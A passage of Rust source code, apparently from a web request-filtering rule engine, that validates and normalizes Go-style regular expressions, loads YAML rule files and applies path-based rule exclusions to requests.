                    return Some((index, "unexpected )", pattern.to_owned()));
                }
                _ => {}
            }
        }
        if in_class && !(class_first && chars[index] == '^') {
            class_first = false;
        }
        previous_unescaped = Some(chars[index]);
        index += 1;
    }
    (!open_parens.is_empty()).then(|| (chars.len(), "missing closing )", pattern.to_owned()))
}

fn invalid_go_character_class(pattern: &str) -> Option<(usize, &'static str, String)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut class_start = None;
    let mut in_posix_class = false;
    let mut class_first = false;
    let mut previous_unescaped = None;
    while index < chars.len() {
        if chars[index] == '\\' {
            if chars.get(index + 1) == Some(&'Q') && class_start.is_none() {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
            } else {
                index += 2;
            }
            previous_unescaped = None;
            continue;
        }
        if class_start.is_some() {
            if chars[index] == '[' && chars.get(index + 1) == Some(&':') {
                if let Some(relative_end) = chars[index + 2..]
                    .windows(2)
                    .position(|pair| pair == [':', ']'])
                {
                    let end = index + 2 + relative_end + 2;
                    in_posix_class = true;
                    previous_unescaped = Some(':');
                    index = end - 1;
                    continue;
                }
            }
            if chars[index] == ']' {
                if in_posix_class && previous_unescaped == Some(':') {
                    in_posix_class = false;
                    class_first = false;
                } else if class_first {
                    class_first = false;
                } else if !in_posix_class {
                    class_start = None;
                }
            } else if !(class_first && chars[index] == '^') {
                class_first = false;
            }
        } else if chars[index] == '[' {
            class_start = Some(index);
            class_first = true;
        }
        previous_unescaped = Some(chars[index]);
        index += 1;
    }
    class_start.map(|start| {
        (
            chars.len(),
            "missing closing ]",
            chars[start..].iter().collect(),
        )
    })
}

fn invalid_go_class_range(pattern: &str) -> Option<(usize, String)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut in_class = false;
    let mut class_first = false;
    while index < chars.len() {
        if !in_class {
            if chars[index] == '\\' {
                if chars.get(index + 1) == Some(&'Q') {
                    index += 2;
                    while index < chars.len() {
                        if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                            index += 2;
                            break;
                        }
                        index += 1;
                    }
                } else {
                    index += 2;
                }
                continue;
            }
            if chars[index] == '[' {
                in_class = true;
                class_first = true;
            }
            index += 1;
            continue;
        }
        if chars[index] == '[' && chars.get(index + 1) == Some(&':') {
            if let Some(relative_end) = chars[index + 2..]
                .windows(2)
                .position(|pair| pair == [':', ']'])
            {
                index += 2 + relative_end + 2;
                class_first = false;
                continue;
            }
        }
        if chars[index] == ']' && !class_first {
            in_class = false;
            index += 1;
            continue;
        }
        if class_first && chars[index] == '^' {
            index += 1;
            continue;
        }
        class_first = false;
        if chars[index] == '\\'
            && matches!(
                chars.get(index + 1),
                Some('d' | 'D' | 's' | 'S' | 'w' | 'W' | 'p' | 'P')
            )
        {
            index += 2;
            if matches!(chars[index - 1], 'p' | 'P') && chars.get(index) == Some(&'{') {
                index += 1;
                while index < chars.len() && chars[index] != '}' {
                    index += 1;
                }
                if index < chars.len() {
                    index += 1;
                }
            }
            continue;
        }
        if let Some((low, low_end)) = go_regex_class_scalar(&chars, index) {
            if chars.get(low_end) == Some(&'-') && chars.get(low_end + 1) != Some(&']') {
                if let Some((high, high_end)) = go_regex_class_scalar(&chars, low_end + 1) {
                    if high < low {
                        return Some((index, chars[index..high_end].iter().collect()));
                    }
                    index = high_end;
                    continue;
                }
            }
            index = low_end;
            continue;
        }
        index += 1;
    }
    None
}

fn go_regex_class_scalar(chars: &[char], index: usize) -> Option<(u32, usize)> {
    let ch = *chars.get(index)?;
    if ch != '\\' {
        return Some((ch as u32, index + 1));
    }
    let escaped = *chars.get(index + 1)?;
    match escaped {
        'a' => Some(('\u{7}' as u32, index + 2)),
        'f' => Some(('\u{c}' as u32, index + 2)),
        'n' => Some(('\n' as u32, index + 2)),
        'r' => Some(('\r' as u32, index + 2)),
        't' => Some(('\t' as u32, index + 2)),
        'v' => Some(('\u{b}' as u32, index + 2)),
        '0'..='7' => {
            if escaped != '0'
                && !chars
                    .get(index + 2)
                    .is_some_and(|ch| matches!(ch, '0'..='7'))
            {
                return None;
            }
            let mut value = escaped.to_digit(8)?;
            let mut end = index + 2;
            while end < (index + 4).min(chars.len()) && matches!(chars[end], '0'..='7') {
                value = value * 8 + chars[end].to_digit(8)?;
                end += 1;
            }
            Some((value, end))
        }
        'x' => {
            if chars.get(index + 2) == Some(&'{') {
                let mut end = index + 3;
                let mut value = 0_u32;
                while let Some(digit) = chars.get(end).and_then(|ch| ch.to_digit(16)) {
                    value = value.checked_mul(16)?.checked_add(digit)?;
                    end += 1;
                }
                (chars.get(end) == Some(&'}')).then_some((value, end + 1))
            } else {
                let high = chars.get(index + 2)?.to_digit(16)?;
                let low = chars.get(index + 3)?.to_digit(16)?;
                Some((high * 16 + low, index + 4))
            }
        }
        ch if ch.is_ascii() && !ch.is_ascii_alphanumeric() => Some((ch as u32, index + 2)),
        _ => None,
    }
}

fn invalid_go_nested_repeat_size(pattern: &str) -> Option<(usize, String)> {
    let source_repeats = go_counted_repeat_spans(pattern);
    if source_repeats.len() < 2 {
        return None;
    }
    let normalized = go_regex_pattern(pattern);
    let ast = parse_regex_ast(&normalized)
        .or_else(|| normalized.strip_suffix('\\').and_then(parse_regex_ast))?;
    let mut repeat_index = 0;
    let invalid_repeat = find_invalid_nested_repeat(&ast, &mut repeat_index)?;
    let (start, end) = *source_repeats.get(invalid_repeat)?;
    Some((
        start,
        pattern.chars().skip(start).take(end - start).collect(),
    ))
}

fn has_invalid_nested_repeat_size(pattern: &str) -> bool {
    if go_counted_repeat_spans(pattern).len() < 2 {
        return false;
    }
    let Some(ast) = parse_regex_ast(pattern) else {
        return false;
    };
    find_invalid_nested_repeat(&ast, &mut 0).is_some()
}

fn parse_regex_ast(pattern: &str) -> Option<regex_syntax::ast::Ast> {
    let mut parser = regex_syntax::ast::parse::ParserBuilder::new();
    parser.octal(true).nest_limit(GO_REGEX_NEST_LIMIT);
    parser.build().parse(pattern).ok()
}

fn go_repeat_parse_error(pattern: &str) -> Option<(usize, &'static str, String)> {
    let mut parser = regex_syntax::ast::parse::ParserBuilder::new();
    parser.octal(true).nest_limit(GO_REGEX_NEST_LIMIT);
    let Err(error) = parser.build().parse(pattern) else {
        return None;
    };
    if !matches!(
        error.kind(),
        regex_syntax::ast::ErrorKind::RepetitionMissing
    ) {
        return None;
    }
    let span = error.span();
    let byte_offset = span.start.offset;
    let offset = pattern
        .get(..byte_offset)
        .unwrap_or_default()
        .chars()
        .count();
    if let Some(expression) = previous_go_repeat(pattern, byte_offset) {
        return Some((
            offset,
            "invalid nested repetition operator",
            expression.to_owned(),
        ));
    }
    Some((
        offset,
        "missing argument to repetition operator",
        pattern
            .get(byte_offset..span.end.offset)
            .unwrap_or(pattern)
            .to_owned(),
    ))
}

fn find_invalid_nested_repeat(
    ast: &regex_syntax::ast::Ast,
    repeat_index: &mut usize,
) -> Option<usize> {
    use regex_syntax::ast::{Ast, RepetitionKind};
    match ast {
        Ast::Repetition(repetition) => {
            if let Some(index) = find_invalid_nested_repeat(&repetition.ast, repeat_index) {
                return Some(index);
            }
            if matches!(repetition.op.kind, RepetitionKind::Range(_)) {
                let index = *repeat_index;
                *repeat_index += 1;
                if !repeat_tree_valid(ast, 1000) {
                    return Some(index);
                }
            }
        }
        Ast::Group(group) => return find_invalid_nested_repeat(&group.ast, repeat_index),
        Ast::Alternation(alternation) => {
            for ast in &alternation.asts {
                if let Some(index) = find_invalid_nested_repeat(ast, repeat_index) {
                    return Some(index);
                }
            }
        }
        Ast::Concat(concat) => {
            for ast in &concat.asts {
                if let Some(index) = find_invalid_nested_repeat(ast, repeat_index) {
                    return Some(index);
                }
            }
        }
        _ => {}
    }
    None
}

fn repeat_tree_valid(ast: &regex_syntax::ast::Ast, budget: u64) -> bool {
    use regex_syntax::ast::{Ast, RepetitionKind, RepetitionRange};
    match ast {
        Ast::Repetition(repetition) => {
            let (is_counted, count) = match &repetition.op.kind {
                RepetitionKind::Range(RepetitionRange::Exactly(value)) => (true, *value as u64),
                RepetitionKind::Range(RepetitionRange::AtLeast(min)) => (true, *min as u64),
                RepetitionKind::Range(RepetitionRange::Bounded(_, max)) => (true, *max as u64),
                _ => (false, 1),
            };
            let count = count.max(1);
            if is_counted && count > budget {
                return false;
            }
            repeat_tree_valid(
                &repetition.ast,
                if is_counted { budget / count } else { budget },
            )
        }
        Ast::Group(group) => repeat_tree_valid(&group.ast, budget),
        Ast::Alternation(alternation) => alternation
            .asts
            .iter()
            .all(|ast| repeat_tree_valid(ast, budget)),
        Ast::Concat(concat) => concat.asts.iter().all(|ast| repeat_tree_valid(ast, budget)),
        _ => true,
    }
}

fn go_counted_repeat_spans(pattern: &str) -> Vec<(usize, usize)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut spans = Vec::new();
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut class_first = false;
    let mut previous_unescaped = None;
    while index < chars.len() {
        if chars[index] == '\\' {
            if chars.get(index + 1) == Some(&'Q') && !in_class {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
            } else {
                index += 2;
            }
            previous_unescaped = None;
            continue;
        }
        if chars[index] == '[' {
            if in_class && chars.get(index + 1) == Some(&':') {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
                class_first = true;
            }
        } else if chars[index] == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
                class_first = false;
            } else if in_class && class_first {
                class_first = false;
            } else if in_class {
                in_class = false;
                class_first = false;
            }
        }
        if !in_class
            && chars[index] == '{'
            && let Some((mut end, _, _)) = go_repeat_bounds(&chars, index)
        {
            if chars.get(end) == Some(&'?') {
                end += 1;
            }
            spans.push((index, end));
            index = end;
            previous_unescaped = None;
            continue;
        }
        if in_class && !(class_first && chars[index] == '^') {
            class_first = false;
        }
        previous_unescaped = Some(chars[index]);
        index += 1;
    }
    spans
}

fn go_invalid_repeat_size(pattern: &str) -> Option<(usize, String)> {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut class_first = false;
    let mut previous_unescaped = None;
    while index < chars.len() {
        if chars[index] == '\\' {
            if chars.get(index + 1) == Some(&'Q') {
                index += 2;
                while index < chars.len() {
                    if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                        index += 2;
                        break;
                    }
                    index += 1;
                }
            } else {
                index += 2;
            }
            previous_unescaped = None;
            continue;
        }
        if chars[index] == '[' {
            if in_class && chars.get(index + 1) == Some(&':') {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
                class_first = true;
            }
        } else if chars[index] == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
                class_first = false;
            } else if in_class && class_first {
                class_first = false;
            } else if in_class {
                in_class = false;
                class_first = false;
            }
        }
        if !in_class
            && chars[index] == '{'
            && let Some((end, min, max)) = go_repeat_bounds(&chars, index)
            && (min > 1000 || max.is_some_and(|value| value > 1000 || min > value))
        {
            return Some((index, chars[index..end].iter().collect()));
        }
        if in_class && !(class_first && chars[index] == '^') {
            class_first = false;
        }
        previous_unescaped = Some(chars[index]);
        index += 1;
    }
    None
}

fn previous_go_repeat(pattern: &str, end: usize) -> Option<&str> {
    let prefix = pattern.get(..end)?;
    let chars = prefix.chars().collect::<Vec<_>>();
    let last = *chars.last()?;
    if last == '?' && chars.len() > 1 {
        let repeat_end = chars.len() - 1;
        let previous = chars[repeat_end - 1];
        if matches!(previous, '*' | '+' | '?') {
            let backslashes = chars[..repeat_end - 1]
                .iter()
                .rev()
                .take_while(|&&ch| ch == '\\')
                .count();
            if backslashes % 2 == 0 {
                let start_byte = prefix.char_indices().nth(repeat_end - 1)?.0;
                return pattern.get(start_byte..end);
            }
        }
        if previous == '}' {
            let start = chars[..repeat_end].iter().rposition(|&ch| ch == '{')?;
            let (parsed_end, _, _) = go_repeat_bounds(&chars[..repeat_end], start)?;
            if parsed_end == repeat_end {
                let start_byte = prefix.char_indices().nth(start)?.0;
                return pattern.get(start_byte..end);
            }
        }
    }
    if matches!(last, '*' | '+' | '?') {
        let backslashes = chars[..chars.len() - 1]
            .iter()
            .rev()
            .take_while(|&&ch| ch == '\\')
            .count();
        if backslashes % 2 == 0 {
            return pattern.get(end - last.len_utf8()..end);
        }
    }
    if last != '}' {
        return None;
    }
    let start = chars.iter().rposition(|&ch| ch == '{')?;
    let backslashes = chars[..start]
        .iter()
        .rev()
        .take_while(|&&ch| ch == '\\')
        .count();
    if backslashes % 2 != 0 {
        return None;
    }
    let (repeat_end, _, _) = go_repeat_bounds(&chars, start)?;
    if repeat_end != chars.len() {
        return None;
    }
    let start_byte = prefix.char_indices().nth(start)?.0;
    pattern.get(start_byte..end)
}

fn has_invalid_go_unicode_properties(pattern: &str) -> bool {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    while index < chars.len() {
        if chars[index] != '\\' {
            index += 1;
            continue;
        }
        let Some(&kind) = chars.get(index + 1) else {
            break;
        };
        if kind == 'Q' {
            index += 2;
            while index < chars.len() {
                if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                    index += 2;
                    break;
                }
                index += 1;
            }
            continue;
        }
        if matches!(kind, 'p' | 'P') {
            let (name, next_index) = if chars.get(index + 2) == Some(&'{') {
                let start = index + 3;
                let Some(offset) = chars[start..].iter().position(|&ch| ch == '}') else {
                    return false;
                };
                (
                    chars[start..start + offset].iter().collect::<String>(),
                    start + offset + 1,
                )
            } else if let Some(&name) = chars.get(index + 2) {
                (name.to_string(), index + 3)
            } else {
                return false;
            };
            let name = name.strip_prefix('^').unwrap_or(&name);
            if !valid_go_unicode_property(name) {
                return true;
            }
            index = next_index;
            continue;
        }
        index += 2;
    }
    false
}

fn has_invalid_go_octal_escapes(pattern: &str) -> bool {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    while index < chars.len() {
        if chars[index] != '\\' {
            index += 1;
            continue;
        }
        let Some(&escaped) = chars.get(index + 1) else {
            return false;
        };
        if escaped == 'Q' {
            index += 2;
            while index < chars.len() {
                if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                    index += 2;
                    break;
                }
                index += 1;
            }
            continue;
        }
        if matches!(escaped, '1'..='7')
            && !chars
                .get(index + 2)
                .is_some_and(|ch| matches!(ch, '0'..='7'))
        {
            return true;
        }
        index += 2;
    }
    false
}

fn has_rust_only_unicode_escapes(pattern: &str) -> bool {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut index = 0;
    while index < chars.len() {
        if chars[index] != '\\' {
            index += 1;
            continue;
        }
        let Some(&escaped) = chars.get(index + 1) else {
            return false;
        };
        if escaped == 'Q' {
            index += 2;
            while index < chars.len() {
                if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                    index += 2;
                    break;
                }
                index += 1;
            }
            continue;
        }
        if matches!(escaped, 'u' | 'U') {
            return true;
        }
        index += 2;
    }
    false
}

fn normalize_go_capture_names(pattern: &str) -> (String, bool) {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut output = String::with_capacity(pattern.len());
    let mut index = 0;
    let mut capture_index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut previous_unescaped = None;
    let mut invalid_name = false;
    while index < chars.len() {
        let ch = chars[index];
        if ch == '\\' {
            output.push(ch);
            if let Some(&next) = chars.get(index + 1) {
                output.push(next);
                index += 2;
                if next == 'Q' {
                    while index < chars.len() {
                        if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                            output.push('\\');
                            output.push('E');
                            index += 2;
                            break;
                        }
                        output.push(chars[index]);
                        index += 1;
                    }
                }
            } else {
                index += 1;
            }
            previous_unescaped = None;
            continue;
        }
        if !in_class && ch == '(' && chars.get(index + 1) == Some(&'?') {
            let name_start =
                if chars.get(index + 2) == Some(&'P') && chars.get(index + 3) == Some(&'<') {
                    Some(index + 4)
                } else if chars.get(index + 2) == Some(&'<') {
                    Some(index + 3)
                } else {
                    None
                };
            if let Some(name_start) = name_start {
                if let Some(name_end) = chars[name_start..].iter().position(|&ch| ch == '>') {
                    let name_end = name_start + name_end;
                    let name = &chars[name_start..name_end];
                    invalid_name |= name.is_empty()
                        || name
                            .iter()
                            .any(|ch| !ch.is_ascii_alphanumeric() && *ch != '_');
                    output.push_str(&format!("(?P<go_capture_{capture_index}>",));
                    capture_index += 1;
                    index = name_end + 1;
                    previous_unescaped = None;
                    continue;
                }
                invalid_name = true;
            }
        }
        if ch == '[' {
            if in_class && chars.get(index + 1) == Some(&':') {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
            }
        } else if ch == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
            } else if in_class {
                in_class = false;
            }
        }
        output.push(ch);
        previous_unescaped = Some(ch);
        index += 1;
    }
    (output, invalid_name)
}

fn normalize_go_inline_flags(pattern: &str) -> (String, bool) {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut output = String::with_capacity(pattern.len());
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut previous_unescaped = None;
    let mut invalid_flags = false;
    while index < chars.len() {
        let ch = chars[index];
        if ch == '\\' {
            output.push(ch);
            if let Some(&next) = chars.get(index + 1) {
                output.push(next);
                index += 2;
                if next == 'Q' {
                    while index < chars.len() {
                        if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                            output.push('\\');
                            output.push('E');
                            index += 2;
                            break;
                        }
                        output.push(chars[index]);
                        index += 1;
                    }
                }
            } else {
                index += 1;
            }
            previous_unescaped = None;
            continue;
        }
        if !in_class && ch == '(' && chars.get(index + 1) == Some(&'?') {
            let mut cursor = index + 2;
            let mut before_negation = String::new();
            let mut after_negation = String::new();
            let mut negated = false;
            let mut valid = true;
            while let Some(&flag) = chars.get(cursor) {
                if flag == ':' || flag == ')' {
                    break;
                }
                if flag == '-' {
                    if negated {
                        valid = false;
                        break;
                    }
                    negated = true;
                } else if matches!(flag, 'i' | 'm' | 's' | 'U' | 'u' | 'R' | 'x') {
                    if matches!(flag, 'u' | 'R' | 'x') {
                        invalid_flags = true;
                    }
                    if negated {
                        after_negation.push(flag);
                    } else {
                        before_negation.push(flag);
                    }
                } else {
                    valid = false;
                    break;
                }
                cursor += 1;
            }
            if valid && chars.get(cursor).is_some_and(|&ch| ch == ':' || ch == ')') {
                let delimiter = chars[cursor];
                let has_rust_only_flag = before_negation
                    .chars()
                    .chain(after_negation.chars())
                    .any(|flag| matches!(flag, 'u' | 'R' | 'x'));
                if has_rust_only_flag {
                    output.extend(chars[index..=cursor].iter());
                } else {
                    let mut enabled = String::new();
                    let mut disabled = String::new();
                    for flag in ['i', 'm', 's', 'U'] {
                        let before = before_negation.contains(flag);
                        let after = after_negation.contains(flag);
                        if before && !after {
                            enabled.push(flag);
                        }
                        if after {
                            disabled.push(flag);
                        }
                    }
                    if enabled.is_empty() && disabled.is_empty() {
                        valid = false;
                    }
                    if valid {
                        output.push_str("(?");
                        output.push_str(&enabled);
                        if !disabled.is_empty() {
                            output.push('-');
                            output.push_str(&disabled);
                        }
                        output.push(delimiter);
                    } else {
                        output.extend(chars[index..=cursor].iter());
                    }
                }
                index = cursor + 1;
                previous_unescaped = None;
                continue;
            }
        }
        if ch == '[' {
            if in_class && chars.get(index + 1) == Some(&':') {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
            }
        } else if ch == ']' {
            if in_posix_class && previous_unescaped == Some(':') {
                in_posix_class = false;
            } else if in_class {
                in_class = false;
            }
        }
        output.push(ch);
        previous_unescaped = Some(ch);
        index += 1;
    }
    (output, invalid_flags)
}

fn normalize_go_repeat_syntax(pattern: &str) -> (String, bool) {
    let chars = pattern.chars().collect::<Vec<_>>();
    let mut output = String::with_capacity(pattern.len());
    let mut index = 0;
    let mut in_class = false;
    let mut in_posix_class = false;
    let mut previous_unescaped = None;
    let mut class_last_simple = false;
    let mut class_first = true;
    let mut range_endpoint = None;
    let mut invalid_repeat_size = false;
    while index < chars.len() {
        let ch = chars[index];
        if ch == '\\' {
            let escape_start = index;
            output.push(ch);
            if let Some(&next) = chars.get(index + 1) {
                output.push(next);
                index += 2;
                if next == 'Q' {
                    let mut quoted = false;
                    while index < chars.len() {
                        if chars[index] == '\\' && chars.get(index + 1) == Some(&'E') {
                            output.push('\\');
                            output.push('E');
                            index += 2;
                            break;
                        }
                        output.push(chars[index]);
                        quoted = true;
                        index += 1;
                    }
                    class_last_simple = in_class && quoted;
                } else if matches!(next, 'x' | 'p' | 'P') && chars.get(index) == Some(&'{') {
                    output.push('{');
                    index += 1;
                    while index < chars.len() {
                        output.push(chars[index]);
                        index += 1;
                        if chars[index - 1] == '}' {
                            break;
                        }
                    }
                    class_last_simple = in_class && next == 'x';
                } else if in_class {
                    class_last_simple =
                        !matches!(next, 'd' | 'D' | 's' | 'S' | 'w' | 'W' | 'p' | 'P');
                }
            } else {
                index += 1;
            }
            if range_endpoint == Some(escape_start) {
                class_last_simple = false;
                range_endpoint = None;
            }
            class_first = false;
            previous_unescaped = None;
            continue;
        }
        if !in_class && ch == '{' {
            if let Some((end, min, max)) = go_repeat_bounds(&chars, index) {
                invalid_repeat_size |=
                    min > 1000 || max.is_some_and(|value| value > 1000 || min > value);
                output.extend(chars[index..end].iter());
                index = end;
                previous_unescaped = None;
                continue;
            }
            output.push_str(r"\x{7B}");
            index += 1;
            previous_unescaped = None;
            continue;
        }
        if in_class && ch == '-' && chars.get(index + 1) == Some(&'-') {
            if class_last_simple {
                output.push('-');
                output.push_str(r"\x{2D}");
                class_last_simple = false;
                index += 2;
            } else if chars.get(index + 2) == Some(&']') {
                output.push_str(r"\x{2D}\x{2D}");
                class_last_simple = true;
                index += 2;
            } else {
                output.push_str(r"\x{2D}-");
                class_last_simple = false;
                range_endpoint = Some(index + 2);
                index += 2;
            }
            class_first = false;
            previous_unescaped = None;
            continue;
        }
        if in_class
            && ch != '-'
            && chars.get(index + 1) == Some(&'-')
            && chars.get(index + 2) == Some(&'-')
        {
            output.push(ch);
            output.push('-');
            output.push_str(r"\x{2D}");
            class_last_simple = false;
            class_first = false;
            index += 3;
            previous_unescaped = None;
            continue;
        }
        if in_class && chars.get(index + 1) == Some(&ch) && matches!(ch, '&' | '~') {
            let escaped = if ch == '&' { r"\x{26}" } else { r"\x{7E}" };
            output.push_str(escaped);
            output.push_str(escaped);
            index += 2;
            class_last_simple = true;
            class_first = false;
            previous_unescaped = None;
            continue;
        }
        let starts_posix_class = in_class
            && ch == '['
            && chars.get(index + 1) == Some(&':')
            && chars
                .get(index + 2..)
                .is_some_and(|remaining| remaining.windows(2).any(|pair| pair == [':', ']']));
        if in_class && ch == '[' && !starts_posix_class {
            output.push_str(r"\x{5B}");
            class_last_simple = true;
            class_first = false;
            index += 1;
            previous_unescaped = None;
            continue;
        }
        let opens_class = ch == '[' && !in_class;
        let closes_posix_class = ch == ']' && in_posix_class && previous_unescaped == Some(':');
        let closes_class = ch == ']' && in_class && !in_posix_class && !class_first;
        if ch == '[' {
            if starts_posix_class {
                in_posix_class = true;
            } else if !in_class {
                in_class = true;
                class_first = true;
                class_last_simple = false;
            }
        } else if ch == ']' {
            if closes_posix_class {
                in_posix_class = false;
                class_last_simple = false;
            } else if closes_class {
                in_class = false;
                class_last_simple = false;
            }
        }
        if in_class
            && !opens_class
            && !closes_posix_class
            && !closes_class
            && !(class_first && ch == '^')
        {
            if range_endpoint == Some(index) {
                class_last_simple = false;
                range_endpoint = None;
            } else {
                class_last_simple = ch != '-';
                if ch != '-'
                    && chars.get(index + 1) == Some(&'-')
                    && chars.get(index + 2) != Some(&']')
                {
                    range_endpoint = Some(index + 2);
                }
            }
            class_first = false;
        }
        output.push(ch);
        previous_unescaped = Some(ch);
        index += 1;
    }
    (output, invalid_repeat_size)
}

fn go_repeat_bounds(chars: &[char], start: usize) -> Option<(usize, u64, Option<u64>)> {
    let mut index = start + 1;
    let min_start = index;
    while chars.get(index).is_some_and(char::is_ascii_digit) {
        index += 1;
    }
    if index == min_start || (index - min_start > 1 && chars[min_start] == '0') {
        return None;
    }
    let min = chars[min_start..index]
        .iter()
        .fold(0_u64, |value, ch| {
            value
                .saturating_mul(10)
                .saturating_add(ch.to_digit(10).unwrap_or(0) as u64)
        })
        .min(1001);
    let max = if chars.get(index) == Some(&',') {
        index += 1;
        let max_start = index;
        while chars.get(index).is_some_and(char::is_ascii_digit) {
            index += 1;
        }
        if index == max_start {
            None
        } else {
            if index - max_start > 1 && chars[max_start] == '0' {
                return None;
            }
            Some(
                chars[max_start..index]
                    .iter()
                    .fold(0_u64, |value, ch| {
                        value
                            .saturating_mul(10)
                            .saturating_add(ch.to_digit(10).unwrap_or(0) as u64)
                    })
                    .min(1001),
            )
        }
    } else {
        Some(min)
    };
    if chars.get(index) != Some(&'}') {
        return None;
    }
    Some((index + 1, min, max))
}

pub fn read_files(dir: &Path, optional: bool) -> io::Result<Files> {
    let entries = match fs::read_dir(dir) {
        Ok(entries) => entries,
        Err(err) if optional && err.kind() == io::ErrorKind::NotFound => return Ok(Vec::new()),
        Err(err) => {
            return Err(io::Error::new(
                err.kind(),
                format!("read rule directory {:?}: {err}", dir.display().to_string()),
            ));
        }
    };
    let mut paths = Vec::new();
    for entry in entries {
        let entry = entry?;
        if entry.file_type()?.is_dir() {
            continue;
        }
        let path = entry.path();
        if path
            .extension()
            .and_then(|ext| ext.to_str())
            .is_some_and(|ext| ext.eq_ignore_ascii_case("yaml") || ext.eq_ignore_ascii_case("yml"))
        {
            paths.push(path);
        }
    }
    paths.sort_unstable();
    if paths.is_empty() && !optional {
        return Err(io::Error::other(format!(
            "rule directory {:?} contains no YAML files",
            dir.display().to_string()
        )));
    }
    let mut files = Vec::new();
    for path in paths {
        let context = |err: io::Error| {
            io::Error::new(
                err.kind(),
                format!("read rule file {:?}: {err}", path.display().to_string()),
            )
        };
        let data = fs::read(&path).map_err(context)?;
        files.push((path, data));
    }
    Ok(files)
}

#[derive(Clone, Copy, PartialEq)]
enum Kind {
    Request,
    Response,
    UserAgents,
}

#[derive(Clone, Copy, Deserialize, Serialize, PartialEq)]
#[serde(rename_all = "snake_case")]
enum Target {
    Path,
    Query,
    Headers,
    Body,
}

impl Target {
    fn parse(value: &str) -> Option<Self> {
        match value {
            "path" => Some(Self::Path),
            "query" => Some(Self::Query),
            "headers" => Some(Self::Headers),
            "body" => Some(Self::Body),
            _ => None,
        }
    }

    fn as_str(self) -> &'static str {
        match self {
            Self::Path => "path",
            Self::Query => "query",
            Self::Headers => "headers",
            Self::Body => "body",
        }
    }
}

fn canonical_header_name(name: &str) -> String {
    let mut capitalize = true;
    name.bytes()
        .map(|byte| {
            if byte == b'-' {
                capitalize = true;
                byte
            } else if capitalize {
                capitalize = false;
                byte.to_ascii_uppercase()
            } else {
                byte.to_ascii_lowercase()
            }
        })
        .map(char::from)
        .collect()
}

#[derive(Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Exclusion {
    #[serde(deserialize_with = "deserialize_regex")]
    path: Regex,
    #[serde(default)]
    categories: HashSet<String>,
    #[serde(default)]
    rules: HashSet<String>,
    #[serde(default, deserialize_with = "deserialize_methods")]
    methods: HashSet<String>,
    #[serde(default)]
    targets: Vec<Target>,
}

fn deserialize_regex<'de, D: de::Deserializer<'de>>(deserializer: D) -> Result<Regex, D::Error> {
    let pattern = String::deserialize(deserializer)?;
    RegexBuilder::new(&go_regex_pattern(&pattern))
        .octal(true)
        .nest_limit(GO_REGEX_NEST_LIMIT)
        .size_limit(GO_REGEX_SIZE_LIMIT)
        .build()
        .map_err(|err| {
            de::Error::custom(format!(
                "exclusions path {pattern:?}: {}",
                go_regex_error(&pattern, err)
            ))
        })
}

fn deserialize_methods<'de, D: de::Deserializer<'de>>(
    deserializer: D,
) -> Result<HashSet<String>, D::Error> {
    Ok(Vec::<String>::deserialize(deserializer)?
        .into_iter()
        .map(|method| method.trim().to_ascii_uppercase())
        .collect())
}

pub struct Scope<'a> {
    categories: &'a HashMap<String, bool>,
    matched: Vec<&'a Exclusion>,
    method: &'a str,
}

impl<'a> Scope<'a> {
    pub fn new(
        categories: &'a HashMap<String, bool>,
        exclusions: &'a [Exclusion],
        method: &'a Method,
        path: &str,
    ) -> Self {
        let path = percent_decode_str(path).decode_utf8_lossy();
        Self::decoded(categories, exclusions, method.as_str(), &path)
    }

    pub fn decoded(
        categories: &'a HashMap<String, bool>,
        exclusions: &'a [Exclusion],
        method: &'a str,
        path: &str,
    ) -> Self {
        let matched = exclusions
            .iter()
            .filter(|exclusion| exclusion.path.is_match(path))
            .collect();
        Self {
            categories,
            matched,
            method,
        }
    }

    pub fn category_enabled(&self, category: &str) -> bool {
        self.categories.get(category).copied().unwrap_or(true)
    }

    pub fn permits_check(&self, category: &str, name: &str) -> bool {
        self.permits_named(category, name, None)
    }

    fn permits(&self, rule: &Rule, target: Option<Target>) -> bool {
        self.permits_named(&rule.category, &rule.name, target)
    }

    fn permits_named(&self, category: &str, name: &str, target: Option<Target>) -> bool {
        self.category_enabled(category)
            && !self.matched.iter().any(|exclusion| {
                let applies = match target {
                    Some(target) => {
                        (exclusion.methods.is_empty() || exclusion.methods.contains(self.method))
                            && (exclusion.targets.is_empty() || exclusion.targets.contains(&target))
                    }
                    None => exclusion.methods.is_empty() && exclusion.targets.is_empty(),
                };
                applies
                    && (exclusion.categories.is_empty() && exclusion.rules.is_empty()
                        || exclusion.categories.contains(category)
                        || exclusion.rules.contains(name))
            })
    }
}

